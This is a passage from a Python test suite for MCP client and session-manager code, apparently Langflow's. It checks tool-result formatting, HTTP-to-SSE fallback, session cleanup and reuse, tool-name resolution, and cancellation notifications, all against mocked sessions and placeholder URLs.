        _, tools, _ = await update_tools("test-server", server_config, mcp_stdio_client=mock_client)
        assert tools, "update_tools() must return at least one tool"
        return tools[0]

    @pytest.mark.asyncio
    async def test_no_tool_call_id_returns_raw_result(self):
        """Without tool_call_id the raw CallToolResult must be returned (mcp_component compat)."""
        raw = self._make_raw_result(text="hello")
        tool = await self._build_tool_via_update_tools(raw)

        result = await tool.arun({})

        assert result is raw

    @pytest.mark.asyncio
    async def test_with_tool_call_id_returns_tool_message(self):
        """With tool_call_id the result must be a ToolMessage."""
        from langchain_core.messages import ToolMessage

        raw = self._make_raw_result(text="hello")
        tool = await self._build_tool_via_update_tools(raw)

        result = await tool.arun({}, tool_call_id="call-abc-123")

        assert isinstance(result, ToolMessage)
        assert result.name == "get_image"
        assert result.tool_call_id == "call-abc-123"

    @pytest.mark.asyncio
    async def test_tool_message_artifact_holds_raw_call_tool_result(self):
        """The artifact on the returned ToolMessage must be the original raw result."""
        from langchain_core.messages import ToolMessage

        raw = self._make_raw_result(text="hello")
        tool = await self._build_tool_via_update_tools(raw)

        result = await tool.arun({}, tool_call_id="call-abc-123")

        assert isinstance(result, ToolMessage)
        assert result.artifact is raw

    @pytest.mark.asyncio
    async def test_image_content_converted_in_tool_message(self):
        """Image blocks must appear as image_url inside the ToolMessage content."""
        from langchain_core.messages import ToolMessage

        b64 = "abc123=="
        raw = self._make_raw_result(image_data=b64)
        tool = await self._build_tool_via_update_tools(raw)

        result = await tool.arun({}, tool_call_id="call-img-001")

        assert isinstance(result, ToolMessage)
        content = result.content
        assert isinstance(content, list)
        image_blocks = [b for b in content if b.get("type") == "image_url"]
        assert len(image_blocks) == 1
        assert image_blocks[0]["image_url"]["url"] == f"data:image/png;base64,{b64}"

    @pytest.mark.asyncio
    async def test_tool_call_id_is_preserved_for_callbacks(self):
        """Callbacks must still see tool_call_id and the formatted ToolMessage output."""
        from langchain_core.callbacks.base import AsyncCallbackHandler
        from langchain_core.messages import ToolMessage

        class RecordingHandler(AsyncCallbackHandler):
            def __init__(self):
                self.tool_call_ids = []
                self.outputs = []

            async def on_tool_start(
                self,
                serialized,
                input_str,
                *,
                run_id,
                parent_run_id=None,
                tags=None,
                metadata=None,
                inputs=None,
                **kwargs,
            ):
                _ = (serialized, input_str, run_id, parent_run_id, tags, metadata, inputs)
                self.tool_call_ids.append(kwargs.get("tool_call_id"))

            async def on_tool_end(self, output, *, run_id, parent_run_id=None, **kwargs):
                _ = (run_id, parent_run_id, kwargs)
                self.outputs.append(output)

        raw = self._make_raw_result(image_data="abc123==")
        tool = await self._build_tool_via_update_tools(raw)
        handler = RecordingHandler()

        result = await tool.arun({}, tool_call_id="call-img-001", callbacks=[handler])

        assert handler.tool_call_ids == ["call-img-001"]
        assert len(handler.outputs) == 1
        assert isinstance(handler.outputs[0], ToolMessage)
        assert handler.outputs[0].name == "get_image"
        assert handler.outputs[0].artifact is raw
        assert result.name == "get_image"


@pytest.mark.usefixtures("trust_mock_mcp_server")
class TestStreamableHttpTransportPolicy:
    """Mocked streamable HTTP vs SSE: reconnect policy and fallback classification."""

    def _connection_params(self):
        return {
            "url": "http://test-mcp.example/mcp",
            "headers": {},
            "timeout_seconds": 30,
            "verify_ssl": True,
        }

    def _fake_client_session(self):
        inst = MagicMock()
        inst.initialize = AsyncMock()
        inst.__aenter__ = AsyncMock(return_value=inst)
        inst.__aexit__ = AsyncMock(return_value=None)
        return inst

    @pytest.mark.asyncio
    async def test_streamable_success_sse_not_invoked(self):
        manager = MCPSessionManager()
        try:
            fake = self._fake_client_session()
            stream_cm = MagicMock()
            stream_cm.return_value.__aenter__ = AsyncMock(return_value=(MagicMock(), MagicMock(), None))
            stream_cm.return_value.__aexit__ = AsyncMock(return_value=None)
            with (
                patch("lfx.base.mcp.util.ClientSession", return_value=fake),
                patch("mcp.client.streamable_http.streamablehttp_client", stream_cm),
                patch("mcp.client.sse.sse_client") as sse_cm,
            ):
                session, task, transport, sse_lock = await manager._create_streamable_http_session(
                    "test_sess", self._connection_params(), None
                )
                assert transport == "streamable_http"
                assert sse_lock is False
                assert session is fake
                sse_cm.assert_not_called()
            task.cancel()
            with suppress(asyncio.CancelledError):
                await task
        finally:
            await manager.cleanup_all()

    @pytest.mark.asyncio
    async def test_transient_streamable_failure_no_sse_fallback(self):
        manager = MCPSessionManager()
        try:
            fake = self._fake_client_session()
            stream_cm = MagicMock()
            stream_cm.return_value.__aenter__ = AsyncMock(side_effect=ConnectionError("connection refused"))
            stream_cm.return_value.__aexit__ = AsyncMock(return_value=None)
            with (
                patch("lfx.base.mcp.util.ClientSession", return_value=fake),
                patch("mcp.client.streamable_http.streamablehttp_client", stream_cm),
                patch("mcp.client.sse.sse_client") as sse_cm,
            ):
                with pytest.raises(ConnectionError, match="connection refused"):
                    await manager._create_streamable_http_session("test_sess", self._connection_params(), None)
                sse_cm.assert_not_called()
        finally:
            await manager.cleanup_all()

    @pytest.mark.asyncio
    async def test_streamable_404_triggers_sse(self):
        manager = MCPSessionManager()
        try:
            req = httpx.Request("GET", "http://test-mcp.example/mcp")
            resp = httpx.Response(404, request=req)
            err404 = httpx.HTTPStatusError("not found", request=req, response=resp)
            fake_stream = self._fake_client_session()
            fake_sse = self._fake_client_session()
            sessions = iter([fake_stream, fake_sse])

            def client_session_factory(_r, _w, *_args):
                return next(sessions)

            stream_cm = MagicMock()
            stream_cm.return_value.__aenter__ = AsyncMock(side_effect=err404)
            stream_cm.return_value.__aexit__ = AsyncMock(return_value=None)
            sse_cm = MagicMock()
            sse_cm.return_value.__aenter__ = AsyncMock(return_value=(MagicMock(), MagicMock()))
            sse_cm.return_value.__aexit__ = AsyncMock(return_value=None)
            with (
                patch("lfx.base.mcp.util.ClientSession", side_effect=client_session_factory),
                patch("mcp.client.streamable_http.streamablehttp_client", stream_cm),
                patch("mcp.client.sse.sse_client", sse_cm),
            ):
                _session, task, transport, sse_lock = await manager._create_streamable_http_session(
                    "test_sess", self._connection_params(), None
                )
                assert transport == "sse"
                assert sse_lock is True
                sse_cm.assert_called_once()
            task.cancel()
            with suppress(asyncio.CancelledError):
                await task
        finally:
            await manager.cleanup_all()

    @pytest.mark.asyncio
    async def test_validate_connectivity_mcp_session_terminated_returns_false(self):
        manager = MCPSessionManager()
        try:
            mock_session = AsyncMock()
            mock_session.list_tools = AsyncMock(side_effect=RuntimeError("Session terminated"))
            assert await manager._validate_session_connectivity(mock_session) is False
        finally:
            await manager.cleanup_all()

    def test_classify_transient_includes_connection_and_taskgroup_hints(self):
        assert _is_transient_streamable_http_error(ConnectionError("x")) is True
        assert _is_transient_streamable_http_error(RuntimeError("unhandled errors in a TaskGroup")) is True
        req = httpx.Request("GET", "http://x")
        resp_404 = httpx.Response(404, request=req)
        assert _is_transient_streamable_http_error(httpx.HTTPStatusError("x", request=req, response=resp_404)) is False

    def test_sse_fallback_after_404(self):
        req = httpx.Request("GET", "http://x")
        resp_404 = httpx.Response(404, request=req)
        e = httpx.HTTPStatusError("x", request=req, response=resp_404)
        assert _should_attempt_sse_after_streamable_failure(e) is True
        assert _should_attempt_sse_after_streamable_failure(ConnectionError("x")) is False


# ---------------------------------------------------------------------------
# Regression tests for the CPU-spin / workflow-hang fix
# ---------------------------------------------------------------------------


class TestCleanupIntervalFloorGuard:
    """get_session_cleanup_interval() must never return a value below the minimum.

    If the cleanup loop sleeps(0) it spins at 100% CPU and locks the machine.
    """

    def _get_interval(self):
        from lfx.base.mcp.util import get_session_cleanup_interval

        return get_session_cleanup_interval

    def test_returns_configured_value_when_above_minimum(self):
        get_session_cleanup_interval = self._get_interval()
        with patch.object(util, "_get_mcp_setting", return_value=120):
            assert get_session_cleanup_interval() == 120

    def test_clamps_zero_to_minimum(self):
        get_session_cleanup_interval = self._get_interval()
        with patch.object(util, "_get_mcp_setting", return_value=0):
            result = get_session_cleanup_interval()
            assert result >= 30

    def test_clamps_none_to_minimum(self):
        get_session_cleanup_interval = self._get_interval()
        with patch.object(util, "_get_mcp_setting", return_value=None):
            result = get_session_cleanup_interval()
            assert result >= 30

    def test_clamps_negative_to_minimum(self):
        get_session_cleanup_interval = self._get_interval()
        with patch.object(util, "_get_mcp_setting", return_value=-1):
            result = get_session_cleanup_interval()
            assert result >= 30

    def test_clamps_value_below_minimum_to_minimum(self):
        get_session_cleanup_interval = self._get_interval()
        with patch.object(util, "_get_mcp_setting", return_value=5):
            result = get_session_cleanup_interval()
            assert result >= 30


class TestCleanupTaskStartup:
    """The cleanup task must tolerate sync construction and start on first async use."""

    def test_constructor_without_running_loop_defers_cleanup_task(self):
        manager = MCPSessionManager()

        assert manager._cleanup_task is None

    async def test_get_session_starts_deferred_cleanup_task(self):
        manager = MCPSessionManager()
        await manager.cleanup_all()
        manager._cleanup_task = None
        connection_params = {"url": "http://example.test/sse", "headers": {}}
        mock_session = AsyncMock()
        mock_task = MagicMock()
        mock_task.done.return_value = False

        async def fake_create(_session_id, _params, _preferred_transport=None):
            return mock_session, mock_task, "streamable_http", False

        try:
            with patch.object(manager, "_create_streamable_http_session", side_effect=fake_create):
                await manager.get_session("ctx_1", connection_params, "streamable_http")

            assert manager._cleanup_task is not None
            assert not manager._cleanup_task.done()
        finally:
            await manager.cleanup_all()


class TestGetSessionNoBlockingHealthCheck:
    """get_session() must NOT call list_tools() on the hot path.

    Before the fix, every get_session() called _validate_session_connectivity()
    which did a list_tools() RPC (~3 s timeout). With 10 sessions that added
    ~30 s of blocking to every single tool invocation.
    """

    @pytest.fixture
    def manager(self):
        return MCPSessionManager()

    async def test_reuses_live_session_without_calling_list_tools(self, manager):
        """A session whose background task is running must be reused immediately.

        Without any list_tools() call.
        """
        connection_params = {"url": "http://example.test/sse", "headers": {}}
        mock_session = AsyncMock()
        mock_task = AsyncMock()
        mock_task.done = MagicMock(return_value=False)
        mock_task.cancel = MagicMock()

        async def fake_create(_session_id, _params, _preferred_transport=None):
            return mock_session, mock_task, "streamable_http", False

        try:
            with patch.object(manager, "_create_streamable_http_session", side_effect=fake_create):
                # First call creates the session.
                s1 = await manager.get_session("ctx_1", connection_params, "streamable_http")
                # Second call must reuse it — list_tools must never be called.
                with patch.object(manager, "_validate_session_connectivity") as mock_validate:
                    s2 = await manager.get_session("ctx_2", connection_params, "streamable_http")
                    mock_validate.assert_not_called()
            assert s1 is mock_session
            assert s2 is mock_session
            mock_session.list_tools.assert_not_awaited()
        finally:
            await manager.cleanup_all()

    async def test_dead_task_triggers_new_session_without_list_tools(self, manager):
        """A session whose background task is done must be cleaned up and replaced.

        Again without any list_tools() call.
        """
        connection_params = {"url": "http://example.test/sse", "headers": {}}
        mock_session_1 = AsyncMock()
        mock_task_1 = AsyncMock()
        mock_task_1.done = MagicMock(return_value=True)  # already dead
        mock_task_1.cancel = MagicMock()

        mock_session_2 = AsyncMock()
        mock_task_2 = AsyncMock()
        mock_task_2.done = MagicMock(return_value=False)
        mock_task_2.cancel = MagicMock()

        # The dead session is seeded directly, so fake_create is only called
        # once — to produce the replacement session (mock_session_2).
        async def fake_create(_session_id, _params, _preferred_transport=None):
            return mock_session_2, mock_task_2, "streamable_http", False

        try:
            with patch.object(manager, "_create_streamable_http_session", side_effect=fake_create):
                # Seed the dead session directly.
                server_key = manager._get_server_key(connection_params, "streamable_http")
                manager.sessions_by_server[server_key] = {
                    "sessions": {
                        f"{server_key}_0": {
                            "session": mock_session_1,
                            "task": mock_task_1,
                            "type": "streamable_http",
                            "last_used": 0,
                        }
                    },
                    "last_cleanup": 0,
                }
                manager._session_id_counters[server_key] = 1

                with patch.object(manager, "_validate_session_connectivity") as mock_validate:
                    result = await manager.get_session("ctx_new", connection_params, "streamable_http")
                    mock_validate.assert_not_called()

            assert result is mock_session_2
        finally:
            await manager.cleanup_all()


class TestSettingsCacheNotStale:
    """_get_mcp_setting() must read live from the settings service, not a cache.

    The old code used a module-level _mcp_settings_cache dict.  If settings
    changed after startup (hot-reload, test fixture tear-down) the cached value
    would be used forever, masking bugs and causing hard-to-reproduce failures.
    """

    def test_reads_live_value_on_each_call(self):
        """Two consecutive calls must reflect the current settings value.

        Not a value cached from a previous call.
        """
        call_count = 0
        values = [10, 20]

        class FakeSettings:
            @property
            def mcp_session_cleanup_interval(self):
                nonlocal call_count
                v = values[min(call_count, len(values) - 1)]
                call_count += 1
                return v

        fake_service = MagicMock()
        fake_service.settings = FakeSettings()

        with patch.object(util, "get_settings_service", return_value=fake_service):
            first = util._get_mcp_setting("mcp_session_cleanup_interval")
            second = util._get_mcp_setting("mcp_session_cleanup_interval")

        assert first == 10
        assert second == 20


class TestPeriodicCleanupSurvivesUnexpectedError:
    """_periodic_cleanup() must keep running even if an unexpected exception fires.

    The old narrow ``except (RuntimeError, KeyError, ...)`` clause would let
    other exceptions propagate, silently killing the cleanup task forever.
    Sessions would then never be reaped until the process was restarted.
    """

    async def test_cleanup_loop_continues_after_unexpected_exception(self):
        """An unexpected exception inside cleanup must be swallowed.

        The loop must keep sleeping and retrying.
        """
        manager = MCPSessionManager()
        iterations: list[int] = []
        stop = asyncio.Event()

        async def fake_cleanup_idle():
            iterations.append(1)
            if len(iterations) == 1:
                msg = "unexpected error from cleanup"
                raise TypeError(msg)
            if len(iterations) >= 2:
                stop.set()

        try:
            with (
                patch.object(manager, "_cleanup_idle_sessions", side_effect=fake_cleanup_idle),
                patch.object(util, "get_session_cleanup_interval", return_value=0.01),
            ):
                task = asyncio.create_task(manager._periodic_cleanup())
                await asyncio.wait_for(stop.wait(), timeout=2.0)
                task.cancel()
                with suppress(asyncio.CancelledError):
                    await task

            # Both iterations ran — the loop survived the first exception.
            assert len(iterations) >= 2
        finally:
            await manager.cleanup_all()


class _NameFlow:
    """The fields the MCP tool name is derived from."""

    def __init__(self, name: str, flow_id: str, *, action_name: str | None = None):
        self.name = name
        self.id = flow_id
        self.user_id = "123e4567-e89b-12d3-a456-426614174000"
        self.is_component = False
        self.action_name = action_name


class _NameSession:
    """A session whose ``exec`` answers with a fixed flow list."""

    def __init__(self, flows):
        self._flows = flows

    async def exec(self, stmt):  # noqa: ARG002
        class _Result:
            def __init__(self, flows):
                self._flows = flows

            def all(self):
                return self._flows

        return _Result(self._flows)


def _publish(flows, *, is_action: bool = False) -> dict[str, str]:
    """Reproduce the names ``handle_list_tools`` puts on the wire, id by name.

    Kept as a local copy of the publishing rule on purpose: these cells grade the
    call path against what the list path emits, so deriving both from the same
    helper would make them pass by construction and prove nothing.
    """
    published: dict[str, str] = {}
    for flow in flows:
        base_name = (
            util.sanitize_mcp_name(flow.action_name)
            if is_action and flow.action_name
            else util.sanitize_mcp_name(flow.name)
        )
        published[util.get_unique_name(base_name, MAX_MCP_TOOL_NAME_LENGTH, set(published))] = flow.id
    return published


class TestMCPToolNameResolution:
    """A name the server publishes has to be a name the server accepts.

    ``tools/list`` and ``tools/call`` are joined by the tool name and nothing
    else: the client stores the string it was given and sends it back. Every
    cell here calls a name that the list path really published.
    """

    USER_ID = "123e4567-e89b-12d3-a456-426614174000"
    LONG_NAME = "Portfolio Website Code Generator"  # 32 chars: a Langflow starter template

    @pytest.mark.asyncio
    async def test_a_name_longer_than_the_limit_resolves(self):
        flows = [_NameFlow(self.LONG_NAME, "flow-1")]
        published = _publish(flows)
        (name,) = published

        assert len(name) == MAX_MCP_TOOL_NAME_LENGTH
        result = await util.get_flow_snake_case(name, self.USER_ID, _NameSession(flows))

        assert result is not None, f"the server published {name!r} and then refused it"
        assert result.id == "flow-1"

    @pytest.mark.asyncio
    async def test_a_de_duplicated_name_resolves(self):
        flows = [_NameFlow(self.LONG_NAME, "flow-1"), _NameFlow(self.LONG_NAME, "flow-2")]
        published = _publish(flows)

        for name, flow_id in published.items():
            result = await util.get_flow_snake_case(name, self.USER_ID, _NameSession(flows))
            assert result is not None, f"the server published {name!r} and then refused it"
            assert result.id == flow_id

    @pytest.mark.asyncio
    async def test_a_truncated_name_does_not_resolve_to_another_flow(self):
        """The quiet half: one flow's tool running another flow's graph.

        A 32-char name is published truncated to 30. A second flow named exactly
        those 30 chars is published with the ``_1`` suffix, so the bare name now
        belongs to the first flow while the call path regenerates it from the
        second and answers with it. Nothing raises.
        """
        flows = [_NameFlow(self.LONG_NAME, "flow-1"), _NameFlow(self.LONG_NAME[:30], "flow-2")]
        published = _publish(flows)

        for name, flow_id in published.items():
            result = await util.get_flow_snake_case(name, self.USER_ID, _NameSession(flows))
            assert result is not None, f"the server published {name!r} and then refused it"
            assert result.id == flow_id, f"{name!r} ran {result.id}, which is not the flow it was published for"

    @pytest.mark.asyncio
    async def test_a_long_action_name_resolves(self):
        flows = [_NameFlow("Short", "flow-1", action_name=self.LONG_NAME)]
        published = _publish(flows, is_action=True)
        (name,) = published

        result = await util.get_flow_snake_case(name, self.USER_ID, _NameSession(flows), is_action=True)

        assert result is not None, f"the server published {name!r} and then refused it"
        assert result.id == "flow-1"


class TestBuildMcpToolNameMap:
    """The helper both MCP halves derive their names from."""

    LONG_NAME = "Portfolio Website Code Generator"  # 32 chars

    def test_truncates_to_the_published_limit(self):
        name_map = util.build_mcp_tool_name_map([_NameFlow(self.LONG_NAME, "flow-1")])

        assert list(name_map) == ["portfolio_website_code_generat"]

    def test_de_duplicates_in_the_order_the_flows_arrive(self):
        first = _NameFlow(self.LONG_NAME, "flow-1")
        second = _NameFlow(self.LONG_NAME, "flow-2")

        assert util.build_mcp_tool_name_map([first, second]) == {
            "portfolio_website_code_generat": first,
            "portfolio_website_code_gener_1": second,
        }
        # Reversed input, reversed suffix: both call sites order by Flow.id so that
        # which flow holds the bare name cannot flip between a list and a call.
        assert util.build_mcp_tool_name_map([second, first]) == {
            "portfolio_website_code_generat": second,
            "portfolio_website_code_gener_1": first,
        }

    def test_action_name_is_used_only_on_the_project_surface(self):
        flow = _NameFlow("Some Flow", "flow-1", action_name="Renamed Action")

        assert list(util.build_mcp_tool_name_map([flow], is_action=True)) == ["renamed_action"]
        assert list(util.build_mcp_tool_name_map([flow])) == ["some_flow"]

    def test_an_empty_action_name_falls_back_to_the_flow_name(self):
        flow = _NameFlow("Some Flow", "flow-1", action_name=None)

        assert list(util.build_mcp_tool_name_map([flow], is_action=True)) == ["some_flow"]


class _FakeSdkSession:
    """Minimal ClientSession stand-in mirroring BaseSession._request_id and _response_streams."""

    def __init__(self, *, start_request_id: int = 7, mode: str = "hang") -> None:
        self._request_id = start_request_id
        self._response_streams: dict[int, Any] = {}
        self._mode = mode
        self.notifications: list[Any] = []
        self.started: dict[int, asyncio.Event] = {}
        self._started_cond = asyncio.Condition()
        self.call_cancelled: dict[int, bool] = {}
        self.per_tool_behavior: dict[str, str] = {}
        self.notify_error: Exception | None = None
        self.stall_notify: bool = False
        self.notify_cancelled: bool = False
        self.on_notify: Callable[[], None] | None = None
        self.send_tasks: list[asyncio.Task[Any]] = []
        self.release = asyncio.Event()

    async def wait_started(self, count: int) -> None:
        async with self._started_cond:
            await self._started_cond.wait_for(lambda: len(self.started) >= count)

    async def call_tool(self, name: str, arguments: dict[str, Any] | None = None) -> Any:
        del arguments
        request_id = self._request_id
        self._request_id += 1
        self._response_streams[request_id] = object()
        started_event = asyncio.Event()
        started_event.set()
        self.started[request_id] = started_event
        async with self._started_cond:
            self._started_cond.notify_all()
        behavior = self.per_tool_behavior.get(name, self._mode)
        try:
            if behavior == "succeed":
                return SimpleNamespace(content=[name], isError=False)
            if behavior == "fast_succeed":
                await asyncio.sleep(0.02)
                return SimpleNamespace(content=[name], isError=False)
            if behavior == "error":
                raise McpError(ErrorData(code=-32602, message="invalid params"))
            # Default: hang until cancelled or released
            try:
                await self.release.wait()
            except asyncio.CancelledError:
                self.call_cancelled[request_id] = True
                raise
            return SimpleNamespace(content=[name], isError=False)
        finally:
            self._response_streams.pop(request_id, None)

    async def send_notification(self, notification: Any) -> None:
        current = asyncio.current_task()
        if current is not None:
            self.send_tasks.append(current)
        if self.notify_error is not None:
            raise self.notify_error
        if self.on_notify is not None:
            self.on_notify()
        if self.stall_notify:
            try:
                await asyncio.Future()
            except asyncio.CancelledError:
                self.notify_cancelled = True
                raise
        self.notifications.append(notification)


class _FakeSdkSessionWithoutSendNotification:
    """Session stand-in with _response_streams but no send_notification method."""

    def __init__(self, *, start_request_id: int = 7) -> None:
        self._request_id = start_request_id
        self._response_streams: dict[int, Any] = {}
        self.started = asyncio.Event()
        self.release = asyncio.Event()

    async def call_tool(self, name: str, arguments: dict[str, Any] | None = None) -> Any:
        del name, arguments
        request_id = self._request_id
        self._request_id += 1
        self._response_streams[request_id] = object()
        self.started.set()
        try:
            await self.release.wait()
        finally:
            self._response_streams.pop(request_id, None)


def _make_connected_mcp_client(client_class: type, *, timeout: float = 0.05) -> Any:
    client = client_class(tool_execution_timeout=timeout)
    client._connected = True
    if client_class is MCPStdioClient:
        client._connection_params = SimpleNamespace(command="python", args=["server.py"])
    else:
        client._connection_params = {"url": "http://127.0.0.1:9931/mcp"}
    return client


@pytest.mark.parametrize("client_class", [MCPStdioClient, MCPStreamableHttpClient])
class TestMcpToolCancellationNotification:
    """Regression tests for MCP notifications/cancelled emission on tool timeout/cancellation."""

    @pytest.mark.asyncio
    async def test_timeout_sends_cancelled_notification(self, client_class: type) -> None:
        client = _make_connected_mcp_client(client_class, timeout=0.02)
        session = _FakeSdkSession(start_request_id=7, mode="hang")

        with (
            patch.object(client, "_get_or_create_session", new=AsyncMock(return_value=session)),
            pytest.raises(ValueError, match="timed out"),
        ):
            await client._run_tool("slow_tool", {"x": 1})

        assert len(session.notifications) == 1
        notif = session.notifications[0]
        assert notif.root.method == "notifications/cancelled"
        assert notif.root.params.requestId == 7
        assert "timed out" in (notif.root.params.reason or "").lower()

    @pytest.mark.asyncio
    async def test_caller_cancel_sends_cancelled_notification(self, client_class: type) -> None:
        client = _make_connected_mcp_client(client_class, timeout=5.0)
        session = _FakeSdkSession(start_request_id=11, mode="hang")

        with patch.object(client, "_get_or_create_session", new=AsyncMock(return_value=session)):
            task = asyncio.create_task(client._run_tool("slow_tool", {}))
            await session.wait_started(1)
            task.cancel()
            with pytest.raises(asyncio.CancelledError):
                await task

        assert len(session.notifications) == 1
        notif = session.notifications[0]
        assert notif.root.method == "notifications/cancelled"
        assert notif.root.params.requestId == 11
        assert "cancelled" in (notif.root.params.reason or "").lower()

    @pytest.mark.asyncio
    async def test_success_and_ordinary_errors_send_no_notification(self, client_class: type) -> None:
        client = _make_connected_mcp_client(client_class, timeout=1.0)
        session = _FakeSdkSession(start_request_id=1, mode="succeed")
        session.per_tool_behavior = {"good": "succeed", "bad": "error"}

        with patch.object(client, "_get_or_create_session", new=AsyncMock(return_value=session)):
            res = await client._run_tool("good", {})
            assert res.content == ["good"]
            with pytest.raises(McpError):
                await client._run_tool("bad", {})

        assert session.notifications == []

    @pytest.mark.asyncio
    async def test_concurrent_calls_notify_exact_request_id_without_cross_cancelling(self, client_class: type) -> None:
        client_a = _make_connected_mcp_client(client_class, timeout=0.03)
        client_b = _make_connected_mcp_client(client_class, timeout=1.0)
        session = _FakeSdkSession(start_request_id=20, mode="hang")
        session.per_tool_behavior = {"hang_tool": "hang", "fast_tool": "fast_succeed"}

        with (
            patch.object(client_a, "_get_or_create_session", new=AsyncMock(return_value=session)),
            patch.object(client_b, "_get_or_create_session", new=AsyncMock(return_value=session)),
        ):
            task_a = asyncio.create_task(client_a._run_tool("hang_tool", {}))
            task_b = asyncio.create_task(client_b._run_tool("fast_tool", {}))
            res_b = await task_b
            assert res_b.content == ["fast_tool"]
            with pytest.raises(ValueError, match="timed out"):
                await task_a

        assert len(session.notifications) == 1
        assert session.notifications[0].root.params.requestId == 20

    @pytest.mark.asyncio
    async def test_concurrent_cancellations_notify_respective_request_ids(self, client_class: type) -> None:
        client_a = _make_connected_mcp_client(client_class, timeout=5.0)
        client_b = _make_connected_mcp_client(client_class, timeout=5.0)
        session = _FakeSdkSession(start_request_id=30, mode="hang")

        with (
            patch.object(client_a, "_get_or_create_session", new=AsyncMock(return_value=session)),
            patch.object(client_b, "_get_or_create_session", new=AsyncMock(return_value=session)),
        ):
            task_a = asyncio.create_task(client_a._run_tool("tool_a", {}))
            task_b = asyncio.create_task(client_b._run_tool("tool_b", {}))
            await session.wait_started(2)
            task_a.cancel()
            task_b.cancel()
            res_a, res_b = await asyncio.gather(task_a, task_b, return_exceptions=True)

        assert isinstance(res_a, asyncio.CancelledError)
        assert isinstance(res_b, asyncio.CancelledError)
        notified_ids = {n.root.params.requestId for n in session.notifications}
        assert notified_ids == {30, 31}

    @pytest.mark.asyncio
    async def test_failing_send_notification_does_not_mask_timeout_or_cancel(self, client_class: type) -> None:
        client = _make_connected_mcp_client(client_class, timeout=0.02)
        session = _FakeSdkSession(start_request_id=40, mode="hang")
        session.notify_error = RuntimeError("write stream dead")

        with (
            patch.object(client, "_get_or_create_session", new=AsyncMock(return_value=session)),
            pytest.raises(ValueError, match="timed out"),
        ):
            await client._run_tool("slow_tool", {})

        client_cancel = _make_connected_mcp_client(client_class, timeout=5.0)
        with patch.object(client_cancel, "_get_or_create_session", new=AsyncMock(return_value=session)):
            task = asyncio.create_task(client_cancel._run_tool("slow_tool", {}))
            await session.wait_started(2)
            task.cancel()
            with pytest.raises(asyncio.CancelledError):
                await task

    @pytest.mark.asyncio
    async def test_missing_send_notification_does_not_mask_timeout_or_cancel(self, client_class: type) -> None:
        client = _make_connected_mcp_client(client_class, timeout=0.02)
        session = _FakeSdkSessionWithoutSendNotification(start_request_id=50)

        with (
            patch.object(client, "_get_or_create_session", new=AsyncMock(return_value=session)),
            pytest.raises(ValueError, match="timed out"),
        ):
            await client._run_tool("slow_tool", {})

        client_cancel = _make_connected_mcp_client(client_class, timeout=5.0)
        session2 = _FakeSdkSessionWithoutSendNotification(start_request_id=51)
        with patch.object(client_cancel, "_get_or_create_session", new=AsyncMock(return_value=session2)):
            task = asyncio.create_task(client_cancel._run_tool("slow_tool", {}))
            await session2.started.wait()
            task.cancel()
            with pytest.raises(asyncio.CancelledError):
                await task

    @pytest.mark.asyncio
    async def test_stalled_send_notification_times_out_and_cancels_send_task(
        self, client_class: type, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setattr(util, "_CANCEL_NOTIFICATION_TIMEOUT", 0.05)
        client = _make_connected_mcp_client(client_class, timeout=0.02)
        session = _FakeSdkSession(start_request_id=60, mode="hang")
        session.stall_notify = True

        with (
            patch.object(client, "_get_or_create_session", new=AsyncMock(return_value=session)),
            pytest.raises(ValueError, match="timed out"),
        ):
            await client._run_tool("slow_tool", {})

        assert session.notify_cancelled is True
        assert len(session.send_tasks) == 1
        assert session.send_tasks[0].done()
        assert session.send_tasks[0].cancelled()

    @pytest.mark.asyncio
    async def test_caller_cancel_during_completed_send_notification_propagates(self, client_class: type) -> None:
        client = _make_connected_mcp_client(client_class, timeout=0.02)
        session = _FakeSdkSession(start_request_id=70, mode="hang")
        caller_task: asyncio.Task[Any] | None = None

        def cancel_caller_and_finish() -> None:
            assert caller_task is not None
            caller_task.cancel()

        session.on_notify = cancel_caller_and_finish

        async def invoke() -> Any:
            return await client._run_tool("slow_tool", {})

        with patch.object(client, "_get_or_create_session", new=AsyncMock(return_value=session)):
            caller_task = asyncio.create_task(invoke())
            with pytest.raises(asyncio.CancelledError):
                await caller_task

    @pytest.mark.asyncio
    async def test_zero_timeout_does_not_start_sdk_call_or_send_notification(self, client_class: type) -> None:
        client = _make_connected_mcp_client(client_class, timeout=0.0)
        session = _FakeSdkSession(start_request_id=80, mode="hang")

        with (
            patch.object(client, "_get_or_create_session", new=AsyncMock(return_value=session)),
            pytest.raises(ValueError, match="timed out"),
        ):
            await client._run_tool("slow_tool", {}, timeout=0.0)

        assert session.started == {}
        assert session.notifications == []


class TestMcpSessionCleanupCancellation:
    """Regression tests for MCPSessionManager._cleanup_session_by_id cancellation handling."""

    @pytest.mark.asyncio
    async def test_cleanup_cancelled_during_hanging_aclose_cancels_and_reaps_task(self) -> None:
        manager = MCPSessionManager()
        server_key = "stdio_test"
        session_id = f"{server_key}_0"
        aclose_started = asyncio.Event()
        aclose_gate = asyncio.Event()
        bg_cancelled = False

        async def bg_worker() -> None:
            nonlocal bg_cancelled
            try:
                await asyncio.Event().wait()
            except asyncio.CancelledError:
                bg_cancelled = True
                raise

        class HangingCloseSession:
            async def aclose(self) -> None:
                aclose_started.set()
                await aclose_gate.wait()

        bg_task = asyncio.create_task(bg_worker())
        manager._background_tasks.add(bg_task)
        manager.sessions_by_server[server_key] = {
            "sessions": {
                session_id: {
                    "session": HangingCloseSession(),
                    "task": bg_task,
                    "type": "stdio",
                    "last_used": 0,
                }
            },
            "last_cleanup": 0,
        }

        try:
            cleanup_task = asyncio.create_task(manager._cleanup_session_by_id(server_key, session_id))
            await aclose_started.wait()
            cleanup_task.cancel()
            with pytest.raises(asyncio.CancelledError):
                await cleanup_task

            await asyncio.wait_for(asyncio.gather(bg_task, return_exceptions=True), timeout=1.0)
            await asyncio.sleep(0)
            assert bg_cancelled is True
            assert bg_task.done()
            assert bg_task not in manager._background_tasks
        finally:
            await manager.cleanup_all()

    @pytest.mark.asyncio
    async def test_cleanup_cancelled_during_slow_task_shutdown_propagates_cancel(self) -> None:
        manager = MCPSessionManager()
        server_key = "stdio_slow"
        session_id = f"{server_key}_0"
        shutdown_started = asyncio.Event()
        shutdown_release = asyncio.Event()
        double_cancelled = False

        async def slow_shutdown_worker() -> None:
            nonlocal double_cancelled
            try:
                await asyncio.Event().wait()
            except asyncio.CancelledError:
                shutdown_started.set()
                try:
                    await shutdown_release.wait()
                except asyncio.CancelledError:
                    double_cancelled = True
                    raise

        bg_task = asyncio.create_task(slow_shutdown_worker())
        manager._background_tasks.add(bg_task)
        manager.sessions_by_server[server_key] = {
            "sessions": {
